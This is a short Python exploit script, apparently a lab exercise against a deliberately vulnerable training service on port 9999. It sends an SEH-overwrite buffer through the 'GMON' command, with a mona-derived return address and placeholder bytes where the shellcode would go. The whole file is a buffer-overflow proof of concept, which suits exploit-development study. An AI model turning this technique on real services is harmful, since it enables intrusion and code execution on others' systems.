import socket
import time

target = "192.168.0.15"
port = 9999

offset = b"A" * 3514
#625010B4 -> B4105062 -> \xB4\x10\x50\x62 
seh = b"\xB4\x10\x50\x62" #busquei com !mona seh
nseh = b"B" * 4 

shellcode = b"C" * (6474  - len(offset) - len(nseh) - len(seh))

payload = offset + nseh + seh + shellcode

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((target, port))

banner = s.recv(1024)
if not banner:
	print("[!] Sem banner. Serviço pode ter crashado.")

s.send(b"GMON /.:/ " + payload + b"\r\n")
response = s.recv(1024)

if not response:
	print("[!] Sem resposta no PASS. Possível crash.")

s.close()

